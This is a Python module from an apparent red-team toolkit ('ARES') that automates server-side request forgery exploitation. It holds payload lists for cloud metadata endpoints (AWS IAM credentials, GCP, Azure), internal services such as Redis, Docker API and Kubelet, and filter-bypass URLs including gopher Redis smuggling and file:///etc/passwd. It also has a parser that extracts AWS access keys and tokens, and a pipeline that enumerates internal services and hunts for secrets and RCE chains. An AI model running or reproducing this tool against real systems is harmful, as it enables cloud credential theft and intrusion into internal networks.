"""ARES Red Team - Server-Side Request Forgery (SSRF) Exploitation
Discovers and exploits SSRF to access internal services, cloud metadata,
and chain to RCE via internal admin panels.
For authorized penetration testing exercises only.
"""

from __future__ import annotations
import asyncio
import re
import urllib.parse
from dataclasses import dataclass, field
from typing import Optional

from tools.red.web_exploit import _http_request


@dataclass
class SSRFResult:
    vulnerable: bool = False
    param: str = ""
    endpoint: str = ""
    ssrf_type: str = ""  # basic, blind, partial
    internal_access: list[dict] = field(default_factory=list)
    cloud_metadata: dict = field(default_factory=dict)
    evidence: str = ""
    rce_chain: str = ""

    def to_dict(self):
        return {k: v for k, v in self.__dict__.items() if v}


# Internal targets to probe via SSRF
SSRF_INTERNAL_TARGETS = [
    # Cloud metadata endpoints
    ("http://169.254.169.254/latest/meta-data/", "AWS Metadata", "ami-id"),
    ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "AWS IAM Creds", "AccessKeyId"),
    ("http://169.254.169.254/latest/user-data", "AWS User Data", ""),
    ("http://metadata.google.internal/computeMetadata/v1/", "GCP Metadata", ""),
    ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", "Azure Metadata", ""),
    ("http://100.100.100.200/latest/meta-data/", "Alibaba Metadata", ""),
    # Internal services — common CTF & real-world ports
    ("http://127.0.0.1:80/", "Localhost HTTP", "<html"),
    ("http://127.0.0.1:8080/", "Localhost 8080", "<"),
    ("http://127.0.0.1:8081/", "Internal Admin 8081", ""),
    ("http://127.0.0.1:8888/", "Localhost 8888", ""),
    ("http://127.0.0.1:3000/", "Localhost 3000", "<"),
    ("http://127.0.0.1:5000/", "Localhost 5000", ""),
    ("http://127.0.0.1:6379/", "Redis", "redis"),
    ("http://127.0.0.1:9200/", "Elasticsearch", "cluster"),
    ("http://127.0.0.1:27017/", "MongoDB", ""),
    ("http://127.0.0.1:5432/", "PostgreSQL", ""),
    ("http://127.0.0.1:3306/", "MySQL", ""),
    ("http://localhost:8500/v1/agent/self", "Consul", "Config"),
    ("http://localhost:2375/version", "Docker API", "ApiVersion"),
    ("http://localhost:10250/pods", "Kubelet", "PodList"),
    # Internal network
    ("http://10.0.0.1/", "Internal 10.0.0.1", "<"),
    ("http://172.17.0.1/", "Docker Gateway", "<"),
    ("http://192.168.1.1/", "Internal Gateway", "<"),
]

# Paths to try on every discovered internal service (flag/secret hunting)
SSRF_FLAG_PATHS = [
    "/flag", "/flag.txt", "/admin", "/admin/flag", "/secret",
    "/api/flag", "/api/secret", "/api/admin", "/internal",
    "/debug", "/debug/flag", "/env", "/config", "/status",
    "/", "/shell", "/exec", "/cmd", "/run",
]

# SSRF bypass techniques for filters
SSRF_BYPASSES = [
    # IP encoding bypasses
    ("http://0x7f000001/", "Hex IP"),
    ("http://2130706433/", "Decimal IP"),
    ("http://0177.0.0.1/", "Octal IP"),
    ("http://127.1/", "Short IP"),
    ("http://127.0.0.1.nip.io/", "DNS rebinding"),
    ("http://[::1]/", "IPv6 localhost"),
    ("http://[0:0:0:0:0:ffff:127.0.0.1]/", "IPv6-mapped IPv4"),
    # URL parsing bypasses
    ("http://evil.com@127.0.0.1/", "URL auth bypass"),
    ("http://127.0.0.1#@evil.com/", "Fragment bypass"),
    ("http://127.0.0.1%00@evil.com/", "Null byte"),
    ("http://127.0.0.1:80\\@evil.com/", "Backslash bypass"),
    # Protocol smuggling
    ("gopher://127.0.0.1:6379/_INFO%0d%0a", "Gopher Redis"),
    ("dict://127.0.0.1:6379/INFO", "Dict Redis"),
    ("file:///etc/passwd", "File protocol"),
]

# Parameters commonly vulnerable to SSRF
SSRF_PARAMS = [
    "url", "uri", "path", "dest", "redirect", "target", "rurl",
    "domain", "feed", "host", "site", "to", "out", "view",
    "page", "callback", "return", "next", "data", "reference",
    "proxy", "img", "image", "link", "src", "href", "file",
    "document", "folder", "root", "dir", "fetch", "load",
    "request", "api_url", "endpoint", "webhook",
]


async def detect_ssrf(target: str, port: int, path: str, param: str,
                       use_tls: bool = False) -> Optional[SSRFResult]:
    """Test a parameter for SSRF vulnerability."""
    result = SSRFResult(param=param, endpoint=path)

    # Test with internal targets
    for ssrf_url, desc, indicator in SSRF_INTERNAL_TARGETS:
        encoded = urllib.parse.quote(ssrf_url)

        # GET
        test_path = f"{path}?{param}={encoded}"
        status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls, timeout=5)

        if status == 200 and body:
            # Check if we got internal content
            if indicator and indicator.lower() in body.lower():
                result.vulnerable = True
                result.ssrf_type = "basic"
                result.evidence = f"SSRF via {param} -> {desc}"
                result.internal_access.append({
                    "url": ssrf_url, "desc": desc,
                    "response": body[:300],
                })

                # Extract cloud metadata
                if "169.254.169.254" in ssrf_url:
                    result.cloud_metadata = _parse_cloud_metadata(body, ssrf_url)

                # Check for RCE chain potential
                if "Docker" in desc or "Kubelet" in desc or "Consul" in desc:
                    result.rce_chain = f"SSRF -> {desc} -> RCE possible"

                return result

            # Even without indicator, response different from normal = potential blind SSRF
            if len(body) > 10 and "<html" not in body.lower()[:50]:
                result.internal_access.append({
                    "url": ssrf_url, "desc": f"{desc} (possible)",
                    "response_size": len(body),
                })

    # Test bypass techniques if basic test failed
    for bypass_url, bypass_desc in SSRF_BYPASSES[:8]:
        encoded = urllib.parse.quote(bypass_url)
        test_path = f"{path}?{param}={encoded}"
        status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls, timeout=3)

        if status == 200 and body and ("root:" in body or "ApiVersion" in body or "ami-id" in body):
            result.vulnerable = True
            result.ssrf_type = "bypass"
            result.evidence = f"SSRF via {bypass_desc}: {bypass_url}"
            result.internal_access.append({
                "url": bypass_url, "desc": bypass_desc,
                "response": body[:200],
            })
            return result

    if result.internal_access:
        result.vulnerable = True
        result.ssrf_type = "partial"
        return result

    return None


def _parse_cloud_metadata(body: str, url: str) -> dict:
    """Extract useful info from cloud metadata."""
    meta = {"provider": "unknown", "raw": body[:500]}
    if "169.254.169.254" in url:
        meta["provider"] = "AWS"
        if "AccessKeyId" in body:
            key_match = re.search(r'"AccessKeyId"\s*:\s*"([^"]+)"', body)
            secret_match = re.search(r'"SecretAccessKey"\s*:\s*"([^"]+)"', body)
            token_match = re.search(r'"Token"\s*:\s*"([^"]+)"', body)
            if key_match:
                meta["aws_access_key"] = key_match.group(1)
            if secret_match:
                meta["aws_secret_key"] = secret_match.group(1)[:10] + "..."
            if token_match:
                meta["aws_session_token"] = token_match.group(1)[:20] + "..."
    return meta


async def scan_for_ssrf(target: str, port: int = 80, use_tls: bool = False,
                         paths: list[str] = None) -> list[SSRFResult]:
    """Scan endpoints for SSRF."""
    if paths is None:
        paths = ["/", "/api", "/api/v1", "/fetch", "/proxy", "/load",
                 "/redirect", "/url", "/image", "/preview", "/webhook"]

    results = []
    sem = asyncio.Semaphore(5)  # Slow to avoid flooding

    async def _test(path, param):
        async with sem:
            r = await detect_ssrf(target, port, path, param, use_tls)
            if r and r.vulnerable:
                results.append(r)

    tasks = [_test(p, pr) for p in paths for pr in SSRF_PARAMS[:15]]
    await asyncio.gather(*tasks)
    return results


async def smart_ssrf_exploit(target: str, port: int = 80, use_tls: bool = False) -> dict:
    """Full intelligent SSRF exploitation pipeline.

    1. Discover API endpoints by probing the target
    2. Extract hints about internal services from responses
    3. Test every endpoint+param for SSRF
    4. On SSRF hit: enumerate internal services dynamically
    5. Hunt for flags/secrets on every reachable internal service

    Returns dict with: vulnerable, flag, evidence, internal_services, rce_chain
    """
    import json as _json
    result = {
        "vulnerable": False,
        "flag": "",
        "evidence": [],
        "internal_services": [],
        "rce_chain": "",
    }

    scheme = "https" if use_tls else "http"

    # ── STEP 1: Discover target endpoints and hints ──────────────────
    discovered_endpoints = set()
    discovered_internal = []  # (host, port, desc) from target hints

    # Probe common info/discovery endpoints
    probe_paths = ["/", "/info", "/status", "/api", "/api/v1", "/health",
                   "/debug", "/config", "/.well-known", "/sitemap.xml",
                   "/robots.txt", "/swagger.json", "/openapi.json"]

    for probe in probe_paths:
        try:
            status, body, _ = await _http_request(target, port, probe, use_tls=use_tls, timeout=3)
            if status == 200 and body:
                # Try to parse JSON for endpoint/service hints
                try:
                    data = _json.loads(body)
                    _extract_hints(data, discovered_endpoints, discovered_internal)
                except (ValueError, TypeError):
                    pass
                # Look for URLs and paths in response
                for match in re.finditer(r'"(/[a-zA-Z0-9_/.-]+)"', body):
                    ep = match.group(1)
                    if len(ep) < 50 and not ep.endswith(('.css', '.js', '.png', '.ico')):
                        discovered_endpoints.add(ep)
        except Exception:
            pass

    # Always include standard SSRF-prone endpoints
    discovered_endpoints.update(["/fetch", "/proxy", "/load", "/url", "/redirect",
                                  "/image", "/preview", "/webhook", "/api/fetch",
                                  "/api/proxy", "/request"])

    # ── STEP 2: Test every endpoint+param for SSRF ───────────────────
    ssrf_hits = []
    canary = "http://127.0.0.1:80/"
    sem = asyncio.Semaphore(8)

    async def _quick_ssrf_test(path, param):
        async with sem:
            test_path = f"{path}?{param}={urllib.parse.quote(canary)}"
            try:
                status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls, timeout=4)
                if status == 200 and body and len(body.strip()) > 2:
                    # Verify it's not just the normal page
                    normal_status, normal_body, _ = await _http_request(
                        target, port, f"{path}?{param}=nothing", use_tls=use_tls, timeout=3)
                    if body != normal_body:
                        ssrf_hits.append((path, param, body))
            except Exception:
                pass

    tasks = [_quick_ssrf_test(p, pr)
             for p in discovered_endpoints
             for pr in SSRF_PARAMS[:20]]
    await asyncio.gather(*tasks)

    if not ssrf_hits:
        return result

    result["vulnerable"] = True

    # ── STEP 3: Use confirmed SSRF to enumerate internal services ────
    # Use first confirmed hit for exploitation
    ssrf_path, ssrf_param, _ = ssrf_hits[0]
    result["evidence"].append(f"SSRF confirmed: {ssrf_path}?{ssrf_param}=<url>")

    # Build internal targets list: static + discovered
    internal_targets = list(SSRF_INTERNAL_TARGETS)
    for host, iport, desc in discovered_internal:
        base = f"http://{host}:{iport}"
        internal_targets.insert(0, (f"{base}/", desc, ""))  # prioritize discovered

    reachable_services = []

    async def _probe_internal(internal_url, desc, indicator):
        async with sem:
            probe_url = f"{ssrf_path}?{ssrf_param}={urllib.parse.quote(internal_url)}"
            try:
                status, body, _ = await _http_request(target, port, probe_url, use_tls=use_tls, timeout=5)
                if status == 200 and body and len(body.strip()) > 2:
                    reachable_services.append((internal_url, desc, body))
            except Exception:
                pass

    tasks = [_probe_internal(url, desc, ind) for url, desc, ind in internal_targets]
    await asyncio.gather(*tasks)

    for url, desc, body in reachable_services:
        result["internal_services"].append({"url": url, "desc": desc, "response_preview": body[:200]})

    # ── STEP 4: Hunt for flags on every reachable internal service ────
    flag_pattern = re.compile(r'flag\{[^}]+\}', re.IGNORECASE)

    async def _hunt_flag(base_url, desc):
        async with sem:
            for flag_path in SSRF_FLAG_PATHS:
                full_url = base_url.rstrip("/") + flag_path
                probe_url = f"{ssrf_path}?{ssrf_param}={urllib.parse.quote(full_url)}"
                try:
                    status, body, _ = await _http_request(target, port, probe_url, use_tls=use_tls, timeout=4)
                    if status == 200 and body:
                        # Check for flag
                        fm = flag_pattern.search(body)
                        if fm:
                            result["flag"] = fm.group(0)
                            result["evidence"].append(f"FLAG via SSRF -> {full_url}")
                            return True
                        # Check for secrets/RCE opportunities
                        if any(kw in body.lower() for kw in ["root:", "password", "secret_key", "api_key", "token"]):
                            result["evidence"].append(f"Sensitive data at {full_url}: {body[:100]}")
                        if any(kw in body.lower() for kw in ["admin", "shell", "exec", "command"]):
                            result["evidence"].append(f"Potential RCE at {full_url}")
                            result["rce_chain"] = f"SSRF -> {desc} -> {flag_path}"
                except Exception:
                    pass
        return False

    # Hunt on all reachable services
    for url, desc, body in reachable_services:
        # Check the initial response for a flag first
        fm = flag_pattern.search(body)
        if fm:
            result["flag"] = fm.group(0)
            result["evidence"].append(f"FLAG in initial probe of {url}")
            return result

    # Deep hunt across all paths
    tasks = [_hunt_flag(url, desc) for url, desc, _ in reachable_services]
    await asyncio.gather(*tasks)

    return result


def _extract_hints(data, endpoints: set, internal: list):
    """Recursively extract endpoint and internal service hints from JSON."""
    if isinstance(data, dict):
        for key, val in data.items():
            if key in ("endpoints", "routes", "paths"):
                if isinstance(val, list):
                    for ep in val:
                        if isinstance(ep, str) and ep.startswith("/"):
                            endpoints.add(ep)
            if key in ("services", "internal_services", "backends"):
                if isinstance(val, list):
                    for svc in val:
                        if isinstance(svc, str) and ":" in svc:
                            parts = svc.rsplit(":", 1)
                            try:
                                internal.append((parts[0], int(parts[1]), f"Discovered: {svc}"))
                            except ValueError:
                                pass
            if key in ("hint", "message", "info") and isinstance(val, str):
                # Extract host:port patterns from hints
                for m in re.finditer(r'(\w+):(\d{2,5})', val):
                    try:
                        internal.append((m.group(1), int(m.group(2)), f"Hint: {m.group(0)}"))
                    except ValueError:
                        pass
            _extract_hints(val, endpoints, internal)
    elif isinstance(data, list):
        for item in data:
            _extract_hints(item, endpoints, internal)
